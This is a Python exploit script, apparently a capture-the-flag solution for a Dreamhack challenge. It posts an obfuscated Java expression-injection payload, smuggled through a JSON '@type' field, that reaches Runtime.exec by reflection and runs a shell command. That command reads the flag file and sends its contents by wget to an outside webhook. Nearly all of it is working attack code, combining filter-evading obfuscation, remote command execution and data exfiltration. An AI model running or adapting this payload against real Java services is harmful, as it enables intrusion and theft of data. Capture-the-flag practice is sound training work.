import requests

url = 'http://host3.dreamhack.games:19259/'
s = requests.Session()

def obf_str(s):
    return "new String(new char[]{%s})" %  ",".join(str(ord(c)) for c in s)

def build_payload(cmd):
    payload = [
        f'#a={obf_str("java.lang.Runtime")}',
        f'#b={obf_str("java.beans.Expression")}',
        f'#c={obf_str("getRuntime")}',
        '#ctt="".getClass().forName(#b)',
        '#fctt=#ctt.getConstructors()[0]',
        '#target1="".getClass().forName(#a)',

        '#arr1=new String[0]',
        '#expr1=#fctt.newInstance(#target1,#c,#arr1)',

        '#rt=#expr1.getValue()',
        f'#sh={obf_str("/bin/sh")}',
        f'#dashc={obf_str("-c")}',
        f'#cmd={obf_str(cmd)}',
        '#cmdarr=new String[]{#sh,#dashc,#cmd}',
        f'#ec={obf_str("exec")}',
        '#arr2=new Cloneable[1]',
        '#arr2[0]=#cmdarr',
        '#expr2=#fctt.newInstance(#rt,#ec,#arr2)',
        '#fp=#expr2.getValue()',
    ]

    payload = ','.join(payload).replace('"', '\\"')

    return f'x","@type": "com.ctf.invitation.invitation.exception.InvalidKeyException", "message": "{payload}'

webhook = 'https://bdvbfek.request.dreamhack.games'
cmd = 'cat /flag'
cmd = 'wget -qO- --post-data="$(%s)" %s' % (cmd, webhook)

res = s.post(f"{url}/write", data={
    "host": "x",
    "date": "2026-01-01",
    "location": "x",
    "description": build_payload(cmd)
})

print("> Sent payload")